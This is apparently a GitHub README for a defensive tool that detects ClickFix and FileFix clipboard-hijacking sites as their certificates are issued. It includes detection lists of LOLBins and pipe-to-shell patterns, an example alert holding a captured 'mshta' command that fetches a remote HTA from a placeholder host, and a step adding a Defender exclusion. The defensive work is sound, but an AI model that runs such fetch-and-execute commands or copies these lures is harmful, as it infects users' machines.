# Proactive ClickFix & FileFix Threat Hunter

An automated, real-time external threat-hunting pipeline designed to detect **ClickFix**, **FileFix**, and social-engineering clipboard-hijacking campaigns at the moment of SSL/TLS certificate issuance—before domains are submitted to public threat intelligence feeds.

Built in Python using **Certificate Transparency (CT) log ingestion**, **SQLite delayed scheduling**, **dual-OS headless Playwright detonation**, and **automated multi-layer payload deobfuscation**, optimized to run smoothly on systems with **8 GB of RAM**.

---

## System Architecture

```mermaid
flowchart TD
    subgraph Ingestion["1. Real-Time Certificate Ingestion"]
        CT["RFC 6962 CT Logs<br/>(Cloudflare Nimbus, DigiCert, Sectigo)"] --> SAN["X.509 SAN & Precert Parser<br/>(cryptography.x509)"]
        CS["CertStream WebSocket<br/>(wss://certstream.calidog.io/)"] --> Filter
        SAN --> Filter{"Domain & TLD Filter<br/>(Lure Keywords + Abuse TLDs)"}
    end

    subgraph Scheduler["2. Delayed Activation Scheduler"]
        Filter -->|Match| DB[("SQLite Queue<br/>(clickfix_queue.db)")]
        DB --> T0["T+0m Immediate Scan"]
        DB --> T15["T+15m Delayed Scan"]
        DB --> T60["T+60m Delayed Scan"]
    end

    subgraph Detonation["3. Dual-OS Headless Browser Detonation (Max 3 Workers)"]
        T0 & T15 & T60 --> Win["Windows 11 Chrome Context<br/>(platform: Win32)"]
        Win -->|No Hit / Cloaked| Mac["macOS Safari Context<br/>(platform: MacIntel)"]
        Win & Mac --> Hook["Clipboard & DOM Hooks<br/>(writeText, write, execCommand, inputs)"]
    end

    subgraph Analysis["4. Payload Deobfuscation & IOC Output"]
        Hook -->|Lure / Payload Detected| Deob["deobfuscator.py<br/>(URL Decode + Nested UTF-16LE/UTF-8 Base64)"]
        Deob --> Out[("clickfix_hits.jsonl<br/>(C2 URLs, IPs & Decoded Commands)")]
    end
```

---

## Key Features

* **Proactive CT Log Ingestion (Zero Third-Party Feed Dependency):**
  * Automatically discovers active RFC 6962 Certificate Transparency logs via Google Chrome's live `log_list.json` (Cloudflare Nimbus, DigiCert, Sectigo, GoDaddy) and parses real X.509 Subject Alternative Name (SAN) domains directly from `X509Entry` and `PrecertEntry` structures.
  * Includes a live **CertStream** WebSocket listener with automatic reconnection.
* **Multi-Vector ClickFix & FileFix Detection:**
  * Detects all major social-engineering execution lures across Windows, macOS, Linux, and web browsers (Run dialog, File Explorer address bar, Win+X Terminal, macOS Spotlight/Terminal, and Browser DevTools Self-XSS).
* **Multi-API Clipboard Hooking:**
  * Injects browser init scripts to intercept silent and interactive clipboard writes across `navigator.clipboard.writeText()`, `navigator.clipboard.write()` (`ClipboardItem` blobs), and legacy `document.execCommand('copy')`, alongside hidden `<textarea>` and `<input>` inspection.
* **Dual-OS Cloaking Bypass:**
  * Sequentially detonates candidate domains using spoofed **Windows 11 Chrome** (`Win32`) and **macOS Safari** (`MacIntel`) profiles to defeat OS-based user-agent cloaking.
* **Delayed Activation Rescanning (`T+0m`, `T+15m`, `T+60m`):**
  * Threat actors frequently mint SSL certificates 15–60 minutes before uploading the malicious kit. A disk-backed SQLite scheduler automatically re-scans candidate domains at `T+0m`, `T+15m`, and `T+60m`.
* **Automated Payload Deobfuscation & IOC Extraction:**
  * Automatically URL-decodes and recursively decodes UTF-16LE (PowerShell `-EncodedCommand`) and UTF-8 Base64 layers to extract C2 URLs, IP addresses, and staged dropper commands.
* **8 GB RAM Optimization:**
  * Caps concurrency at 3 bounded async workers, blocks heavy images/fonts/media at the network layer, and enforces strict Chromium context disposal.

---

## Detection Coverage Matrix

| Variant | Target Surface | Social Engineering Lure | Monitored Payloads / LOLBins |
| :--- | :--- | :--- | :--- |
| **Classic Run Dialog** | Windows (`Win + R`) | `Win + R` → `Ctrl + V` → `Enter` | `mshta`, `powershell`, `cmd`, `conhost`, `rundll32`, `regsvr32`, `bitsadmin`, `certutil`, `msiexec` |
| **FileFix** | Windows Explorer | `Win + E` / `Ctrl + L` / `Alt + D` → `Ctrl + V` | Remote WebDAV / SMB UNC paths (`\\`, `@SSL`), local script execution |
| **Power User Terminal** | Windows (`Win + X`) | `Win + X` → Terminal / PowerShell → `Ctrl + V` | `pwsh`, `wt.exe`, `irm`, `iex`, `-EncodedCommand` |
| **Browser DevTools (Self-XSS)** | Cross-Platform Browser | `F12` / `Ctrl + Shift + I` → `allow pasting` → `Ctrl + V` | `document.cookie`, `localStorage`, `fetch()`, `eval()` |
| **macOS Terminal** | macOS (`Cmd + Space`) | `Cmd + Space` → Terminal → `Cmd + V` → `Return` | `osascript`, `curl ... \| bash`, `zsh -c`, `xattr -c` |
| **Linux Terminal** | Linux (`Ctrl + Alt + T`) | `Ctrl + Alt + T` → `Ctrl + Shift + V` → `Enter` | `/bin/bash`, `/bin/sh`, `wget`, `chmod +x` |

---

## Repository Structure

```text
ClickFixHunter/
├── hunter.py             # Main CT log ingestion, SQLite scheduler, and dual-OS Playwright engine
├── deobfuscator.py       # Recursive URL & Base64 (UTF-16LE / UTF-8) decoder and C2 IOC extractor
├── requirements.txt      # Python package dependencies
├── .gitignore            # Excludes venv, SQLite queue DB, and live JSONL hit logs
├── README.md             # Project documentation, architecture diagram, and setup guide
├── clickfix_queue.db     # Auto-generated SQLite database for delayed scan tasks (gitignored)
└── clickfix_hits.jsonl   # Auto-generated JSONL log of confirmed ClickFix hits & IOCs (gitignored)
```

---

## Installation & Setup (Windows 10 / 11)

### 1. Prerequisites
* **Python 3.11+** (Ensure **"Add python.exe to PATH"** is checked during installation)
* **8 GB RAM minimum** (Close heavy desktop browsers during long hunting sessions for optimal performance)

### 2. Clone & Configure Virtual Environment
Open **Command Prompt (`cmd.exe`)** or **PowerShell**:

```cmd
git clone https://github.com/<your-username>/ClickFixHunter.git
cd ClickFixHunter
python -m venv venv
venv\Scriptsctivate
```

### 3. Install Dependencies & Headless Chromium
```cmd
pip install -r requirements.txt
playwright install chromium
```

### 4. Windows Defender Exclusion (Recommended)
Because `clickfix_hits.jsonl` logs live malicious PowerShell and MSHTA command strings to disk, Windows Defender may quarantine the output file upon detection:
1. Open **Windows Security** → **Virus & threat protection** → **Manage settings**.
2. Scroll to **Exclusions** → **Add or remove exclusions** → Add the `ClickFixHunter` project folder.

---

## Usage & Monitoring

### Start the Live Hunter
Run with `-u` for unbuffered real-time console output:
```cmd
venv\Scripts\python.exe -u hunter.py
```

### Monitor Confirmed Hits in Real Time
Open a second PowerShell terminal to tail `clickfix_hits.jsonl` as alerts are written:
```powershell
while (!(Test-Path .\clickfix_hits.jsonl)) { Start-Sleep 5 }; Get-Content .\clickfix_hits.jsonl -Wait
```

### Inspect the SQLite Delayed Scan Queue
Check pending `T+0m`, `T+15m`, and `T+60m` tasks at any time:
```cmd
venv\Scripts\python.exe -c "import sqlite3; conn=sqlite3.connect('clickfix_queue.db'); print(conn.execute('SELECT stage, status, COUNT(*) FROM scan_tasks GROUP BY stage, status').fetchall())"
```

---

## Example Alert Output (`clickfix_hits.jsonl`)

```json
{
  "timestamp": "2026-12-22T17:15:42.819402+00:00",
  "scan_stage": "T+15m",
  "domain": "verify-human-check.top",
  "os_profile": "Windows_11_Chrome",
  "final_url": "https://verify-human-check.top/",
  "matched_dom": [
    "windows + r",
    "ctrl + v",
    "navigator.clipboard.writetext"
  ],
  "matched_payload": [
    "mshta",
    "powershell"
  ],
  "captured_clipboard": [
    "mshta.exe https://cdn-stage.example.top/payload.hta"
  ],
  "deobfuscated_analysis": {
    "decoded_commands": [],
    "c2_urls": [
      "https://cdn-stage.example.top/payload.hta"
    ],
    "c2_ips": []
  }
}
```

---

## Disclaimer

This tool is intended strictly for **authorized defensive security research, threat intelligence collection, and infrastructure monitoring**. Do not execute captured payloads outside of an isolated malware analysis sandbox.
